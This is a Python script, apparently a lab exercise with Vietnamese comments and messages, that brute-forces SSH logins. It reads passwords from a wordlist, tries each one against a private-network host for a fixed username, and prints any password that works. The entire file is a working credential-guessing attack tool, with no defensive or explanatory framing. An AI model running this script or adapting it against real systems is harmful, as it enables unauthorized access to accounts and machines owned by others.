#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
KICH BAN 1 - SSH brute-force
"""
import paramiko
import time

HOST = "192.168.1.20"
USER = "User"
WORDLIST = "password.txt"

def ssh_bruteforce():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    
    try:
        with open(WORDLIST, "r", encoding="utf-8") as f:
            passwords = [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"[!] Lỗi: Không tìm thấy tệp {WORDLIST}")
        return

    print(f"[*] Bắt đầu tấn công SSH Brute-force tới {HOST} (User: {USER})...\n")

    for pwd in passwords:
        try:
            client.connect(HOST, port=22, username=USER, password=pwd, timeout=3, banner_timeout=3)
            print(f"[+] THÀNH CÔNG! Username: {USER} | Password: {pwd}")
            client.close()
            return True
        except paramiko.AuthenticationException:
            print(f"[-] Thất bại: {pwd}")
            time.sleep(1)
        except Exception as e:
            print(f"[!] Lỗi kết nối: {e}")
            break
            
    print("\n[-] Tấn công kết thúc.")
    return False

if __name__ == "__main__":
    ssh_bruteforce()
